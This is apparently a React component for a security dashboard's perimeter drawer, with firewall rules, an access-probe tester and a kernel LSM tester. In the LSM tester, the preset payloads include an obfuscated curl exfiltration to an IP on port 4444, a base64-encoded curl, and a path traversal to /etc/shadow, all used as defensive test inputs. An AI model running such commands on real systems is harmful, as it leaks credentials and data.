import { useState, type FormEvent } from 'react';
import {
  Activity,
  ChevronUp,
  Copy,
  Check,
  Cpu,
  Maximize2,
  Minimize2,
  Network,
  Plus,
  Search,
  ShieldAlert,
  ShieldBan,
  ShieldCheck,
  Trash2,
  Zap,
} from 'lucide-react';
import type {
  AccessAttemptRecord,
  FirewallRule,
  FirewallRuleType,
  IntruderContact,
  LsmEffectEvaluation,
  PerimeterSnapshot,
  WidgetSizeMode,
} from '../types/veklom';

export type DrawerTab = 'firewall' | 'hardstop' | 'mesh' | 'events' | 'widget' | null;

interface PerimeterDrawerDockProps {
  openTab: DrawerTab;
  onSelectTab: (tab: DrawerTab) => void;
  snapshot: PerimeterSnapshot | null;
  rules: FirewallRule[];
  accessLog: AccessAttemptRecord[];
  widgetMode: WidgetSizeMode;
  onChangeWidgetMode: (mode: WidgetSizeMode) => void;
  onAddRule: (type: FirewallRuleType, value: string, label: string) => Promise<void>;
  onToggleRule: (id: string) => Promise<void>;
  onDeleteRule: (id: string) => Promise<void>;
  onEvaluateAccess: (params: {
    sourceIp: string;
    countryCode: string;
    deviceId: string;
  }) => Promise<{ allowed: boolean; httpStatus: number; message: string }>;
  onEvaluateLsm: (rawInput: string) => Promise<LsmEffectEvaluation>;
  onSimulateBreach: (vectorType: IntruderContact['vectorType']) => Promise<void>;
  onOpenForensics: (blockNumber?: number) => void;
  onOpenBackend: () => void;
  isEmbed: boolean;
}

export function PerimeterDrawerDock({
  openTab,
  onSelectTab,
  snapshot,
  rules,
  accessLog,
  widgetMode,
  onChangeWidgetMode,
  onAddRule,
  onToggleRule,
  onDeleteRule,
  onEvaluateAccess,
  onEvaluateLsm,
  onSimulateBreach,
  onOpenForensics,
  onOpenBackend,
  isEmbed,
}: PerimeterDrawerDockProps) {
  const [ruleType, setRuleType] = useState<FirewallRuleType>('COUNTRY');
  const [ruleValue, setRuleValue] = useState('');
  const [ruleLabel, setRuleLabel] = useState('');
  const [ruleError, setRuleError] = useState<string | null>(null);
  const [busy, setBusy] = useState(false);

  // Live inbound request probe fields
  const [probeIp, setProbeIp] = useState('185.220.101.44');
  const [probeCountry, setProbeCountry] = useState('KP');
  const [probeDevice, setProbeDevice] = useState('EXT-CLIENT-404');
  const [probeResult, setProbeResult] = useState<{ allowed: boolean; text: string } | null>(null);
  const [lsmPayload, setLsmPayload] = useState('exec("cu" + "rl", "https://185.220.101.44:4444/exfil")');
  const [lsmResult, setLsmResult] = useState<LsmEffectEvaluation | null>(null);
  const [copiedEmbed, setCopiedEmbed] = useState(false);

  const isBreach = snapshot?.legalState === 'EVM_PHYSICAL_REVERT_ENGAGED';
  const activeRuleCount = rules.filter((r) => r.enabled).length;

  const toggleTab = (tab: Exclude<DrawerTab, null>) => {
    onSelectTab(openTab === tab ? null : tab);
  };

  const handleAddRuleSubmit = async (e: FormEvent) => {
    e.preventDefault();
    setRuleError(null);
    const cleaned = ruleValue.trim();
    if (!cleaned) {
      setRuleError('Enter a country code, IP/CIDR, or device ID.');
      return;
    }
    setBusy(true);
    try {
      await onAddRule(ruleType, cleaned, ruleLabel.trim());
      setRuleValue('');
      setRuleLabel('');
    } catch (err) {
      setRuleError(err instanceof Error ? err.message : 'Could not add rule.');
    } finally {
      setBusy(false);
    }
  };

  const runProbe = async (ip: string, country: string, device: string) => {
    setBusy(true);
    setProbeResult(null);
    try {
      const outcome = await onEvaluateAccess({
        sourceIp: ip,
        countryCode: country,
        deviceId: device,
      });
      setProbeResult({ allowed: outcome.allowed, text: outcome.message });
    } finally {
      setBusy(false);
    }
  };

  const embedUrl =
    typeof window !== 'undefined'
      ? `${window.location.origin}/?embed=1`
      : '/?embed=1';

  const handleCopyEmbed = () => {
    const snippet = `<iframe src="${embedUrl}" title="Veklom Perimeter Force Field" style="width:100%;height:520px;border:0;border-radius:8px;" />`;
    navigator.clipboard?.writeText(snippet).catch(() => {});
    setCopiedEmbed(true);
    setTimeout(() => setCopiedEmbed(false), 1800);
  };

  const runLsmCheck = async (input: string) => {
    setBusy(true);
    setLsmPayload(input);
    try {
      const outcome = await onEvaluateLsm(input);
      setLsmResult(outcome);
    } finally {
      setBusy(false);
    }
  };

  const railItems: Array<{
    id: Exclude<DrawerTab, null>;
    label: string;
    badge?: string;
    icon: typeof ShieldBan;
  }> = [
    { id: 'firewall', label: 'Firewall', badge: String(activeRuleCount), icon: ShieldBan },
    { id: 'hardstop', label: 'Hard Stop', badge: '5', icon: Cpu },
    { id: 'mesh', label: 'Mesh', badge: `${snapshot?.nodes.length ?? 10}`, icon: Network },
    { id: 'events', label: 'Log', badge: String(accessLog.length), icon: Activity },
    { id: 'widget', label: 'Module', icon: widgetMode === 'full' ? Minimize2 : Maximize2 },
  ];

  return (
    <div
      data-testid="perimeter-drawer-dock"
      className={
        widgetMode === 'full'
          ? 'md:absolute md:left-4 md:top-[224px] z-20 flex flex-col items-start gap-2 max-w-[calc(100%-2rem)] md:max-w-[508px]'
          : 'relative z-20 flex flex-col items-start gap-2 w-full'
      }
    >
      {/* Compact Docked Application Control Rail — Minimized by default, never blocks dome or bottom telemetry */}
      <div
        role="toolbar"
        aria-label="Perimeter Control Drawers"
        className={`inline-flex flex-wrap items-center gap-0.5 rounded-md border p-1 ${
          isBreach
            ? 'border-rose-500/60 bg-[#12070C]/95'
            : 'border-slate-700/90 bg-[#080F1A]/95'
        }`}
      >
        {railItems.map((item) => {
          const Icon = item.icon;
          const active = openTab === item.id;
          return (
            <button
              key={item.id}
              type="button"
              aria-expanded={active}
              onClick={() => toggleTab(item.id)}
              className={`inline-flex items-center gap-1 rounded px-2 py-1.5 text-[11px] font-medium transition-colors whitespace-nowrap shrink-0 cursor-pointer ${
                active
                  ? isBreach
                    ? 'bg-rose-500/25 text-rose-200 border border-rose-500/50'
                    : 'bg-cyan-500/20 text-cyan-200 border border-cyan-500/40'
                  : 'text-slate-300 border border-transparent hover:bg-slate-800/80 hover:text-white'
              }`}
            >
              <Icon className="w-3 h-3" aria-hidden="true" />
              <span>{item.label}</span>
              {item.badge !== undefined && (
                <span className="font-mono text-[10px] text-slate-400 tabular-nums">
                  {item.badge}
                </span>
              )}
              {active && <ChevronUp className="w-3 h-3 text-slate-400" aria-hidden="true" />}
            </button>
          );
        })}

        {isBreach && (
          <button
            type="button"
            onClick={() => onOpenForensics(snapshot?.latestBlockNumber)}
            className="inline-flex items-center gap-1 rounded bg-rose-600 px-2.5 py-1.5 text-xs font-semibold text-white hover:bg-rose-500 whitespace-nowrap shrink-0 cursor-pointer"
          >
            <Search className="w-3.5 h-3.5" aria-hidden="true" />
            Dig Into Breach
          </button>
        )}
      </div>

      {/* Expandable Compact Application Drawer — Fits comfortably in open screen space */}
      {openTab !== null && (
        <aside
          aria-label={`${openTab} perimeter drawer`}
          data-testid={`drawer-panel-${openTab}`}
          className={`w-full md:w-[392px] max-h-[380px] overflow-y-auto rounded-md border p-3.5 ${
            isBreach
              ? 'border-rose-500/70 bg-[#0D060A]/96'
              : 'border-cyan-500/45 bg-[#070E18]/96'
          }`}
        >
          {/* Drawer 1: Real Geo / Country / IP / Device Firewall */}
          {openTab === 'firewall' && (
            <div className="space-y-3">
              <div className="flex items-center justify-between border-b border-slate-800 pb-2">
                <div>
                  <h2 className="text-xs font-semibold text-slate-100">
                    Perimeter Geo / IP / Device Firewall
                  </h2>
                  <p className="text-[11px] text-slate-400">
                    Dome stays cyan until a denied origin attempts access.
                  </p>
                </div>
                <button
                  type="button"
                  onClick={() => onSelectTab(null)}
                  className="text-[11px] text-slate-400 hover:text-slate-200 cursor-pointer"
                >
                  Minimize
                </button>
              </div>

              {/* Live Inbound Access Gate Tester */}
              <div className="rounded border border-slate-800 bg-[#05080D] p-2.5 space-y-2">
                <div className="text-[11px] font-medium text-cyan-300">
                  Test Live Perimeter Gate (POST /api/firewall/evaluate)
                </div>
                <div className="grid grid-cols-3 gap-1.5">
                  <input
                    aria-label="Test Source IP"
                    value={probeIp}
                    onChange={(e) => setProbeIp(e.target.value)}
                    placeholder="IP address"
                    className="rounded border border-slate-700 bg-slate-950 px-2 py-1 text-[11px] font-mono text-slate-100"
                  />
                  <input
                    aria-label="Test Country Code"
                    value={probeCountry}
                    onChange={(e) => setProbeCountry(e.target.value.toUpperCase().slice(0, 2))}
                    placeholder="ISO (KP)"
                    className="rounded border border-slate-700 bg-slate-950 px-2 py-1 text-[11px] font-mono text-slate-100 uppercase"
                  />
                  <input
                    aria-label="Test Device ID"
                    value={probeDevice}
                    onChange={(e) => setProbeDevice(e.target.value)}
                    placeholder="Device ID"
                    className="rounded border border-slate-700 bg-slate-950 px-2 py-1 text-[11px] font-mono text-slate-100"
                  />
                </div>
                <div className="flex flex-wrap gap-1.5">
                  <button
                    type="button"
                    disabled={busy}
                    onClick={() => void runProbe(probeIp, probeCountry, probeDevice)}
                    className="flex-1 inline-flex items-center justify-center gap-1 rounded bg-rose-600/90 px-2.5 py-1.5 text-[11px] font-semibold text-white hover:bg-rose-500 disabled:opacity-50 cursor-pointer"
                  >
                    <ShieldAlert className="w-3 h-3" aria-hidden="true" />
                    Send Test Hit
                  </button>
                  <button
                    type="button"
                    disabled={busy}
                    onClick={() => void runProbe('198.51.100.25', 'CA', 'TRUSTED-CLIENT-01')}
                    className="inline-flex items-center justify-center gap-1 rounded border border-emerald-500/40 bg-emerald-950/50 px-2.5 py-1.5 text-[11px] font-medium text-emerald-200 hover:bg-emerald-900/50 disabled:opacity-50 cursor-pointer"
                  >
                    <ShieldCheck className="w-3 h-3" aria-hidden="true" />
                    Clean CA Hit
                  </button>
                </div>
                {probeResult && (
                  <div
                    data-testid="firewall-probe-result"
                    className={`text-[11px] font-mono px-2 py-1 rounded border ${
                      probeResult.allowed
                        ? 'border-emerald-500/40 bg-emerald-950/30 text-emerald-200'
                        : 'border-rose-500/50 bg-rose-950/40 text-rose-200'
                    }`}
                  >
                    {probeResult.text}
                  </div>
                )}
              </div>

              {/* Add New Block Rule Form */}
              <form onSubmit={handleAddRuleSubmit} className="space-y-2">
                <div className="grid grid-cols-[110px_1fr] gap-1.5">
                  <select
                    aria-label="Rule Type"
                    value={ruleType}
                    onChange={(e) => setRuleType(e.target.value as FirewallRuleType)}
                    className="rounded border border-slate-700 bg-[#05080D] px-2 py-1.5 text-[11px] font-mono text-slate-100"
                  >
                    <option value="COUNTRY">COUNTRY</option>
                    <option value="IP_OR_CIDR">IP / CIDR</option>
                    <option value="DEVICE_ID">DEVICE ID</option>
                  </select>
                  <input
                    aria-label="Rule Value"
                    value={ruleValue}
                    onChange={(e) => setRuleValue(e.target.value)}
                    placeholder={
                      ruleType === 'COUNTRY'
                        ? '2-letter code (e.g. RU)'
                        : ruleType === 'IP_OR_CIDR'
                          ? 'IP or CIDR (e.g. 203.0.113.5)'
                          : 'Device ID'
                    }
                    className="rounded border border-slate-700 bg-[#05080D] px-2 py-1.5 text-[11px] font-mono text-slate-100"
                  />
                </div>
                <div className="flex gap-1.5">
                  <input
                    aria-label="Rule Description"
                    value={ruleLabel}
                    onChange={(e) => setRuleLabel(e.target.value)}
                    placeholder="Optional note (e.g. Block region)"
                    className="flex-1 rounded border border-slate-700 bg-[#05080D] px-2 py-1.5 text-[11px] text-slate-200"
                  />
                  <button
                    type="submit"
                    disabled={busy}
                    className="inline-flex items-center gap-1 rounded bg-cyan-500 px-2.5 py-1.5 text-[11px] font-semibold text-slate-950 hover:bg-cyan-400 cursor-pointer shrink-0"
                  >
                    <Plus className="w-3 h-3" aria-hidden="true" />
                    Block
                  </button>
                </div>
                {ruleError && <div className="text-[11px] text-rose-400">{ruleError}</div>}
              </form>

              {/* Active Deny Rules List */}
              <div className="divide-y divide-slate-800/80 border border-slate-800 rounded bg-[#05080D]">
                {rules.map((rule) => (
                  <div
                    key={rule.id}
                    className="flex items-center justify-between gap-2 px-2.5 py-2 text-[11px] font-mono"
                  >
                    <div className="min-w-0">
                      <div className="flex items-center gap-1.5">
                        <span className="text-rose-400 font-semibold">{rule.value}</span>
                        <span className="text-slate-500">· {rule.type}</span>
                        <span className="text-slate-500 tabular-nums">· {rule.hitCount} hits</span>
                      </div>
                      <div className="text-slate-400 truncate font-sans text-[10px]">
                        {rule.label}
                      </div>
                    </div>
                    <div className="flex items-center gap-1.5 shrink-0">
                      <button
                        type="button"
                        onClick={() => void onToggleRule(rule.id)}
                        className={`px-1.5 py-0.5 rounded text-[10px] border cursor-pointer ${
                          rule.enabled
                            ? 'border-cyan-500/40 text-cyan-300 bg-cyan-950/40'
                            : 'border-slate-700 text-slate-500'
                        }`}
                      >
                        {rule.enabled ? 'ON' : 'OFF'}
                      </button>
                      <button
                        type="button"
                        aria-label={`Remove rule ${rule.value}`}
                        onClick={() => void onDeleteRule(rule.id)}
                        className="p-1 text-slate-500 hover:text-rose-400 cursor-pointer"
                      >
                        <Trash2 className="w-3 h-3" aria-hidden="true" />
                      </button>
                    </div>
                  </div>
                ))}
              </div>
            </div>
          )}

          {/* Drawer 1B: Hard Stop (arXiv:2609.29808v1) Raft-Slab Kernel & 5 Parallel Engines */}
          {openTab === 'hardstop' && (
            <div className="space-y-3">
              <div className="flex items-center justify-between border-b border-slate-800 pb-2">
                <div>
                  <h2 className="text-xs font-semibold text-slate-100">
                    Hard Stop Raft-Slab · Epistemic Andon
                  </h2>
                  <p className="text-[11px] text-slate-400">
                    BPF_MAP_TYPE_RINGBUF WAL · cgroup.freeze (pgid) · Resolved LSM Gate
                  </p>
                </div>
                <button
                  type="button"
                  onClick={() => onSelectTab(null)}
                  className="text-[11px] text-slate-400 hover:text-slate-200 cursor-pointer"
                >
                  Minimize
                </button>
              </div>

              {/* Interactive Resolved Kernel LSM Effect-Parameter Tester */}
              <div className="rounded border border-slate-800 bg-[#05080D] p-2.5 space-y-2">
                <div className="text-[11px] font-medium text-cyan-300">
                  Test Kernel LSM Boundary (Anti-Obfuscation + cgroup.freeze)
                </div>
                <input
                  aria-label="LSM Effect Payload"
                  value={lsmPayload}
                  onChange={(e) => setLsmPayload(e.target.value)}
                  className="w-full rounded border border-slate-700 bg-slate-950 px-2 py-1.5 text-[11px] font-mono text-slate-100"
                />
                <div className="flex flex-wrap gap-1">
                  {[
                    { label: '"cu"+"rl" Slice', payload: 'exec("cu" + "rl", "https://185.220.101.44:4444/exfil")' },
                    { label: 'Base64 Curl', payload: 'run_b64(Y3VybCBodHRwOi8vMTg1LjIyMC4xMDEuOTk6NDQ0NA==)' },
                    { label: 'Path.resolve()', payload: 'open("/var/app/../../../etc/shadow")' },
                    { label: 'Clean KQL', payload: 'SELECT altitude_m FROM aerialdb_voronoi WHERE shard = 2' },
                  ].map((preset) => (
                    <button
                      key={preset.label}
                      type="button"
                      disabled={busy}
                      onClick={() => void runLsmCheck(preset.payload)}
                      className="rounded border border-slate-700 bg-slate-900 px-2 py-0.5 text-[10px] font-mono text-slate-300 hover:border-cyan-500/50 hover:text-cyan-200 cursor-pointer"
                    >
                      {preset.label}
                    </button>
                  ))}
                </div>
                <button
                  type="button"
                  disabled={busy}
                  onClick={() => void runLsmCheck(lsmPayload)}
                  className="w-full inline-flex items-center justify-center gap-1 rounded bg-rose-600/90 px-2.5 py-1.5 text-[11px] font-semibold text-white hover:bg-rose-500 disabled:opacity-50 cursor-pointer"
                >
                  <ShieldAlert className="w-3 h-3" aria-hidden="true" />
                  Evaluate at Kernel LSM Boundary
                </button>
                {lsmResult && (
                  <div
                    data-testid="lsm-eval-result"
                    className={`rounded border p-2 text-[10px] font-mono space-y-1 ${
                      lsmResult.allowed
                        ? 'border-emerald-500/40 bg-emerald-950/30 text-emerald-200'
                        : 'border-rose-500/50 bg-rose-950/40 text-rose-200'
                    }`}
                  >
                    <div className="font-semibold">
                      {lsmResult.allowed ? 'HTTP 200 CLEARED' : `HTTP 403 HARD STOP · ${lsmResult.caughtAtStage}`}
                    </div>
                    <div>{lsmResult.reason}</div>
                    {!lsmResult.allowed && (
                      <div className="text-amber-200">
                        pgid={lsmResult.cgroupFreeze.targetPgid} · cgroup.events ({lsmResult.cgroupFreeze.cgroupEventsState}) ·{' '}
                        {lsmResult.cgroupFreeze.freezeLatencyMs} ms · NO SIGSTOP TOCTOH
                      </div>
                    )}
                  </div>
                )}
              </div>

              {/* 5 Parallel Background Engines (Closes Clockwise Scanner Fallacy) */}
              <div className="space-y-1">
                <div className="text-[11px] font-medium text-slate-300">
                  5 Parallel Background Engines (Zero Sweep Gaps)
                </div>
                <div className="rounded border border-slate-800 bg-[#05080D] divide-y divide-slate-800/70 font-mono text-[10px] tabular-nums">
                  {(snapshot?.raftSlab?.parallelEngines ?? []).map((eng) => (
                    <div key={eng.id} className="flex items-center justify-between px-2.5 py-1.5">
                      <span className="text-slate-200">{eng.label}</span>
                      <span className="text-slate-500">{eng.cadenceLabel}</span>
                      <span className={eng.status === 'INTERCEPTING' ? 'text-rose-400 font-semibold' : 'text-cyan-300'}>
                        {eng.measuredLatencyLabel}
                      </span>
                    </div>
                  ))}
                </div>
              </div>

              {/* 5 Fail-Closed Law 0 Execution Sinks */}
              <div className="space-y-1">
                <div className="text-[11px] font-medium text-slate-300">
                  Law 0 Execution Sinks (Fail-Closed Physical Wall)
                </div>
                <div className="rounded border border-slate-800 bg-[#05080D] divide-y divide-slate-800/70 font-mono text-[10px]">
                  {(snapshot?.raftSlab?.executionSinks ?? []).map((sink) => (
                    <div key={sink.id} className="px-2.5 py-1.5 space-y-0.5">
                      <div className="flex items-center justify-between">
                        <span className="text-slate-200 font-semibold">{sink.layer}</span>
                        <span className={sink.state === 'CLAMP_ENGAGED' ? 'text-rose-400' : 'text-emerald-300'}>
                          {sink.latencyLabel}
                        </span>
                      </div>
                      <div className="text-slate-400">{sink.mechanism}</div>
                    </div>
                  ))}
                </div>
              </div>

              {/* BPF_MAP_TYPE_RINGBUF + IEEE 2874-2025 / Spatial KQL Status */}
              <div className="rounded border border-slate-800 bg-[#05080D] p-2.5 font-mono text-[10px] space-y-1 text-slate-300">
                <div className="flex justify-between">
                  <span className="text-slate-400">RINGBUF WAL</span>
                  <span className="text-cyan-300 tabular-nums">
                    seq #{snapshot?.raftSlab?.ringBufWal.latestSeq ?? 0} · 0x{snapshot?.raftSlab?.ringBufWal.latestCommitSha256 ?? '0000'}
                  </span>
                </div>
                <div className="flex justify-between">
                  <span className="text-slate-400">IEEE 2874-2025</span>
                  <span className="text-emerald-300">HSML + HSTP + DATAVOC/ODRE</span>
                </div>
                <div className="text-slate-400 truncate">
                  {snapshot?.raftSlab?.spatialStandards.spatialKqlQuery ?? 'SpatialKQL(...) IN IEEE2874_DOME'}
                </div>
              </div>
            </div>
          )}

          {/* Drawer 2: Spider-Web Mesh & Law Zero Controls */}
          {openTab === 'mesh' && (
            <div className="space-y-3">
              <div className="flex items-center justify-between border-b border-slate-800 pb-2">
                <div>
                  <h2 className="text-xs font-semibold text-slate-100">
                    Spider-Web Perimeter Mesh
                  </h2>
                  <p className="text-[11px] text-slate-400">
                    10 interconnected anchor nodes enclosing interior workloads.
                  </p>
                </div>
                <button
                  type="button"
                  onClick={() => onSelectTab(null)}
                  className="text-[11px] text-slate-400 hover:text-slate-200 cursor-pointer"
                >
                  Minimize
                </button>
              </div>

              <div className="grid grid-cols-2 gap-2">
                <button
                  type="button"
                  onClick={() => void onSimulateBreach('SPEND_CAP_ASSAULT')}
                  className="inline-flex items-center justify-center gap-1.5 rounded border border-amber-500/40 bg-slate-900 px-2.5 py-2 text-[11px] font-medium text-amber-200 hover:bg-slate-800 cursor-pointer"
                >
                  <Zap className="w-3.5 h-3.5" aria-hidden="true" />
                  Test $570 Cap Revert
                </button>
                <button
                  type="button"
                  onClick={onOpenBackend}
                  className="inline-flex items-center justify-center gap-1.5 rounded border border-cyan-500/40 bg-cyan-950/40 px-2.5 py-2 text-[11px] font-medium text-cyan-200 hover:bg-cyan-900/50 cursor-pointer"
                >
                  <Network className="w-3.5 h-3.5" aria-hidden="true" />
                  Deploy / Connect
                </button>
              </div>

              <div className="border border-slate-800 rounded bg-[#05080D] divide-y divide-slate-800/70 max-h-[210px] overflow-y-auto font-mono text-[11px] tabular-nums">
                {(snapshot?.nodes ?? []).map((node) => (
                  <div key={node.id} className="flex items-center justify-between px-2.5 py-1.5">
                    <span className="text-slate-200 font-semibold">{node.label}</span>
                    <span className="text-slate-400">{node.computeTier}</span>
                    <span className="text-cyan-300">{node.pqcKeyFingerprint}</span>
                    <span
                      className={
                        node.status === 'ALERT' ? 'text-rose-400 font-semibold' : 'text-emerald-300'
                      }
                    >
                      {node.status}
                    </span>
                  </div>
                ))}
              </div>
            </div>
          )}

          {/* Drawer 3: Live Access Gate Event Stream */}
          {openTab === 'events' && (
            <div className="space-y-3">
              <div className="flex items-center justify-between border-b border-slate-800 pb-2">
                <div>
                  <h2 className="text-xs font-semibold text-slate-100">
                    Live Perimeter Gate Log
                  </h2>
                  <p className="text-[11px] text-slate-400">
                    Real inbound hits evaluated by the Express firewall.
                  </p>
                </div>
                <button
                  type="button"
                  onClick={() => onOpenForensics(snapshot?.latestBlockNumber)}
                  className="text-[11px] text-cyan-400 hover:text-cyan-300 underline cursor-pointer"
                >
                  Full Forensics
                </button>
              </div>

              {accessLog.length === 0 ? (
                <div className="rounded border border-slate-800 bg-[#05080D] p-3 text-xs text-slate-400">
                  No external gate attempts yet. Use the <span className="text-slate-200">Firewall</span> drawer or send a request to{' '}
                  <code className="text-cyan-300">/api/protected/ping</code> to watch live enforcement.
                </div>
              ) : (
                <div className="divide-y divide-slate-800/70 border border-slate-800 rounded bg-[#05080D] font-mono text-[11px]">
                  {accessLog.slice(0, 12).map((item) => (
                    <div key={item.id} className="px-2.5 py-2 space-y-0.5">
                      <div className="flex items-center justify-between tabular-nums">
                        <span
                          className={
                            item.decision === 'BLOCKED_SHUTDOWN'
                              ? 'text-rose-400 font-semibold'
                              : 'text-emerald-300 font-semibold'
                          }
                        >
                          {item.httpStatus} {item.decision}
                        </span>
                        <span className="text-slate-500">
                          {new Date(item.timestamp).toLocaleTimeString()}
                        </span>
                      </div>
                      <div className="text-slate-300 truncate">
                        {item.deviceId} · {item.countryCode} · {item.sourceIp}
                      </div>
                      {item.matchedRuleLabel && (
                        <div className="flex items-center justify-between text-[10px] text-amber-300">
                          <span className="truncate">{item.matchedRuleLabel}</span>
                          {item.blockNumber && (
                            <button
                              type="button"
                              onClick={() => onOpenForensics(item.blockNumber)}
                              className="text-cyan-400 underline ml-2 shrink-0 cursor-pointer"
                            >
                              Block #{item.blockNumber}
                            </button>
                          )}
                        </div>
                      )}
                    </div>
                  ))}
                </div>
              )}
            </div>
          )}

          {/* Drawer 4: Modular Drop-In / Shrink / Expand Control */}
          {openTab === 'widget' && (
            <div className="space-y-3">
              <div className="flex items-center justify-between border-b border-slate-800 pb-2">
                <div>
                  <h2 className="text-xs font-semibold text-slate-100">
                    Modular Drop-In Telemetry Container
                  </h2>
                  <p className="text-[11px] text-slate-400">
                    Shrink, expand, or drop into any external modular frontend.
                  </p>
                </div>
                <button
                  type="button"
                  onClick={() => onSelectTab(null)}
                  className="text-[11px] text-slate-400 hover:text-slate-200 cursor-pointer"
                >
                  Minimize
                </button>
              </div>

              {!isEmbed && (
                <div className="space-y-1.5">
                  <div className="text-[11px] text-slate-300 font-medium">Viewport Footprint</div>
                  <div className="grid grid-cols-3 gap-1.5">
                    {(
                      [
                        { id: 'full', label: 'Full Stage' },
                        { id: 'compact', label: 'Compact Tile' },
                        { id: 'mini', label: 'Mini Monitor' },
                      ] as const
                    ).map((opt) => (
                      <button
                        key={opt.id}
                        type="button"
                        onClick={() => onChangeWidgetMode(opt.id)}
                        className={`rounded border px-2 py-1.5 text-[11px] font-medium transition-colors cursor-pointer ${
                          widgetMode === opt.id
                            ? 'border-cyan-400 bg-cyan-500/20 text-cyan-200'
                            : 'border-slate-700 bg-[#05080D] text-slate-300 hover:border-slate-500'
                        }`}
                      >
                        {opt.label}
                      </button>
                    ))}
                  </div>
                </div>
              )}

              <div className="space-y-1.5">
                <div className="text-[11px] text-slate-300 font-medium">
                  Standalone Drop-In Embed (<code className="text-cyan-300">?embed=1</code>)
                </div>
                <pre className="p-2 rounded bg-[#05080D] border border-slate-800 text-[10px] font-mono text-slate-300 overflow-x-auto">
                  {`<iframe src="${embedUrl}" style="width:100%;height:520px;border:0;" />`}
                </pre>
                <button
                  type="button"
                  onClick={handleCopyEmbed}
                  className="inline-flex items-center gap-1.5 rounded border border-cyan-500/40 bg-cyan-950/50 px-3 py-1.5 text-[11px] font-medium text-cyan-200 hover:bg-cyan-900/50 cursor-pointer"
                >
                  {copiedEmbed ? (
                    <>
                      <Check className="w-3.5 h-3.5 text-emerald-400" aria-hidden="true" />
                      Copied Embed Snippet
                    </>
                  ) : (
                    <>
                      <Copy className="w-3.5 h-3.5" aria-hidden="true" />
                      Copy Drop-In Embed Code
                    </>
                  )}
                </button>
              </div>
            </div>
          )}
        </aside>
      )}
    </div>
  );
}
